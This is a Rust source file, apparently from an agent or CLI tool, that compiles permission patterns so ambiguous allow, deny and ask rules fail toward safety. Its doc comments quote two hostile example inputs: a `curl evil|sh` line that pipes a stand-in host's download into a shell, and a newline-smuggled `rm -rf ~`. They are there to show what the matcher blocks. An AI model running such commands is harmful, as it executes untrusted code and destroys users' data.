use regex::Regex;
use std::sync::OnceLock;

use crate::permission::Action;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Kind {
    Glob,
    Regex,
    /// Matches every input, including inputs containing `/` or newlines.
    Any,
}

/// A compiled permission pattern.
///
/// Patterns are compiled with a *polarity*: a pattern that grants access
/// (an `allow` rule or a session allowlist entry) is compiled strictly, while
/// a pattern that restricts access (`deny`/`ask`) is compiled broadly. That
/// way every ambiguity resolves toward the safe side:
///
/// - an invalid regex matches nothing for an allow rule but everything for a
///   deny/ask rule;
/// - an allow regex with no `^`/`$` anchor is wrapped as `^(?:…)$`, so
///   `cargo test` does not match `curl evil|sh # cargo test`;
/// - glob wildcards in allow rules never cross a newline (so `ls *` does not
///   match `ls x\nrm -rf ~`), whereas in deny/ask rules they do.
#[derive(Debug, Clone)]
pub struct Pattern {
    regex: OnceLock<Regex>,
    pub original: String,
    kind: Kind,
    /// `true` for patterns that grant access (allow rules, session allowlist).
    permissive: bool,
}

impl Pattern {
    fn build(pattern: &str, kind: Kind, permissive: bool) -> Self {
        Pattern {
            regex: OnceLock::new(),
            original: pattern.to_string(),
            kind,
            permissive,
        }
    }

    /// A glob pattern with allow (strict) semantics. Used for the session
    /// allowlist.
    pub fn new(pattern: &str) -> Self {
        Self::build(pattern, Kind::Glob, true)
    }

    /// A pattern that matches every input (used for `tool = "<action>"`
    /// simple rules and for a lone `"*"` key).
    pub fn any() -> Self {
        Self::build("*", Kind::Any, false)
    }

    /// Compiles a configured rule pattern for `action`. A lone `"*"` is the
    /// catch-all for the tool, in both glob and regex syntax.
    pub fn for_rule(pattern: &str, is_regex: bool, action: Action) -> Self {
        if pattern.trim() == "*" {
            return Self::any();
        }
        let kind = if is_regex { Kind::Regex } else { Kind::Glob };
        Self::build(pattern, kind, action == Action::Allow)
    }

    fn compile(&self) -> Regex {
        let regex_str = match self.kind {
            Kind::Any => return Regex::new("(?s).*").unwrap(),
            Kind::Regex => {
                let expanded = crate::fs::expand_tilde(&self.original);
                if self.permissive && !is_anchored(&expanded) {
                    format!("^(?:{expanded})$")
                } else {
                    expanded
                }
            }
            Kind::Glob => {
                let expanded = crate::fs::expand_tilde(&self.original);
                glob_to_regex(&expanded, !self.permissive)
            }
        };
        match Regex::new(&regex_str) {
            Ok(re) => re,
            Err(e) if self.permissive => {
                // Fail-safe for allow rules: a typo must never grant access.
                tracing::warn!(
                    "invalid allow pattern {:?}, it will match nothing: {}",
                    self.original,
                    e
                );
                Regex::new("[^\\s\\S]").unwrap()
            }
            Err(e) => {
                // Fail-safe for deny/ask rules: a broken rule still restricts
                // (rather than silently matching nothing).
                tracing::warn!(
                    "invalid deny/ask pattern {:?}, falling back to match-all: {}",
                    self.original,
                    e
                );
                Regex::new("(?s).*").unwrap()
            }
        }
    }

    pub fn matches(&self, input: &str) -> bool {
        self.regex.get_or_init(|| self.compile()).is_match(input)
    }
}

/// `true` when the user already anchored the regex at either end, in which
/// case their anchoring is respected as written.
fn is_anchored(re: &str) -> bool {
    let re = re.trim();
    re.starts_with('^')
        || re.starts_with("\\A")
        || (re.ends_with('$') && !re.ends_with("\\$"))
        || re.ends_with("\\z")
}

/// Converts a glob to an anchored regex. With `cross_newlines`, wildcards
/// match newlines too (used for deny/ask rules); otherwise they never do.
fn glob_to_regex(pattern: &str, cross_newlines: bool) -> String {
    let mut re = String::with_capacity(pattern.len() * 2);
    if cross_newlines {
        re.push_str("(?s)");
    }
    re.push('^');
    let star = if cross_newlines { "[^/]*" } else { "[^/\\n]*" };
    let mut chars = pattern.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '*' => {
                if chars.peek() == Some(&'*') {
                    chars.next();
                    if chars.peek() == Some(&'/') {
                        chars.next();
                        re.push_str("(?:.*/)?");
                    } else {
                        re.push_str(".*");
                    }
                } else {
                    re.push_str(star);
                }
            }
            '?' => re.push('.'),
            '.' => re.push_str("\\."),
            '\\' => re.push_str("\\\\"),
            '(' | ')' | '[' | ']' | '{' | '}' | '+' | '^' | '$' | '|' => {
                re.push('\\');
                re.push(c);
            }
            _ => re.push(c),
        }
    }
    re.push('$');
    re
}
